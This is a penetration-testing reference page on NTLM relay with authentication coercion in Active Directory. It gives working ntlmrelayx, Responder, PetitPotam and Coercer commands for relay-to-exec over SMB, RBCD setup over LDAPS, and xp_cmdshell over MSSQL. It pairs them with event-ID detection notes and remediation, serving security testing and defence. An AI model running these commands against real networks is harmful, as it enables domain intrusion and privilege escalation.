---
id: LM-NTLM-RELAY
title: "NTLM Relay with Authentication Coercion"
category: lateral-movement
attack: ["T1557.001", "T1187", "T1021.002"]
platforms: ["windows", "ad", "network"]
tags: ["ntlm-relay", "coercion", "ntlmrelayx", "petitpotam", "smb-signing"]
tools: ["impacket", "responder", "coercer", "petitpotam"]
risk: high
---
# NTLM Relay with Authentication Coercion

> **ATT&CK:** T1557.001, T1187, T1021.002 · **Category:** Lateral Movement · **Platforms:** windows, ad, network · **OPSEC risk:** high

## Overview

NTLM relay forwards a victim's live NTLM authentication to a third system where that identity is privileged, acting as the victim without ever learning their password or hash — distinct from Pass-the-Hash (LM-PASS-THE-HASH), which reuses material you already hold. On an engagement you capture authentication by poisoning LLMNR/NBT-NS/mDNS (Responder) or by coercing a server to authenticate to you over RPC (PetitPotam/PrinterBug/Coercer), then relay it with ntlmrelayx to SMB for command execution, or to LDAP(S) to configure Resource-Based Constrained Delegation or Shadow Credentials for follow-on takeover. It remains one of the most reliable lateral-movement and escalation paths in AD wherever SMB signing is not enforced.

## Commands

```bash
# Relay captured/coerced SMB authentication to a host where the victim is local admin and run a command (relay-to-exec).
impacket-ntlmrelayx -t smb://<TARGET> -smb2support -c "powershell -enc <B64>"
# Relay to LDAPS and configure Resource-Based Constrained Delegation (RBCD) on the victim computer for later takeover.
impacket-ntlmrelayx -t ldaps://<DC> --delegate-access --escalate-user <CONTROLLED_COMPUTER$>
# Poison LLMNR/NBT-NS/mDNS to capture authentication on the local segment (disable Responder's SMB/HTTP servers so clients relay instead).
responder -I <INTERFACE>
# Coerce the target to authenticate to the relay via MS-EFSRPC (works unauthenticated where unpatched).
python3 PetitPotam.py <LHOST> <TARGET>
# Multi-method coercion (MS-RPRN/PrinterBug, MS-EFSRPC, MS-FSRVP, MS-DFSNM) using whichever RPC the target exposes.
coercer coerce -u <USER> -p '<PASSWORD>' -d <DOMAIN> -l <LHOST> -t <TARGET>
# Relay to MSSQL and execute via xp_cmdshell on a database host (where xp_cmdshell is enabled).
impacket-ntlmrelayx -t mssql://<TARGET> -q "EXEC xp_cmdshell 'whoami'"
```

## Detection & OPSEC

Responder poisoning answers LLMNR (UDP 5355), NBT-NS (UDP 137), and mDNS (UDP 5353) — surfaced by honeytoken name lookups, a new rogue responder on the segment, and NIDS rules on poisoned responses. Coercion leaves RPC traffic to the target (spoolss/MS-RPRN, efsrpc/MS-EFSRPC, etc.) and causes the coerced server (often a machine account) to make an unexpected outbound SMB/HTTP authentication, visible as 4648/4624 on the victim. On the relay target you see 4624 logon type 3 as the relayed identity from the attacker IP, plus the effects of the relayed action: PsExec-style 7045/5145 if -c installs a service, or directory writes for RBCD/Shadow Credentials — 5136 (object modified) and 4662 on msDS-AllowedToActOnBehalfOfOtherIdentity / msDS-KeyCredentialLink, which are high-fidelity tells. NTLM where Kerberos is expected shows as 4776 on the DC. Noisy on the wire but frequently missed without NTLM/coercion monitoring.

## Remediation

Enforce SMB signing (required) on all hosts and LDAP channel binding plus LDAP signing / Extended Protection for Authentication on domain controllers — these break SMB and LDAP relay respectively. Disable LLMNR (GPO 'Turn off multicast name resolution'), NBT-NS, and mDNS to stop poisoning. Mitigate coercion: apply PetitPotam/PrinterBug patches, disable the Print Spooler on servers that do not need it, restrict MS-EFSRPC, and follow Microsoft KB5005413 guidance. Disable NTLM where feasible (Restrict NTLM policies), move to Kerberos, and add privileged accounts to Protected Users. In the SIEM, alert on NTLM anomalies (4776), outbound machine-account authentication, and directory writes to msDS-AllowedToActOnBehalfOfOtherIdentity / msDS-KeyCredentialLink (5136/4662), and detect rogue LLMNR/NBT-NS responders; segment networks and restrict which hosts accept inbound SMB/LDAP.

## References

- https://attack.mitre.org/techniques/T1557/001/
- https://attack.mitre.org/techniques/T1187/
- https://www.thehacker.recipes/ad/movement/ntlm/relay

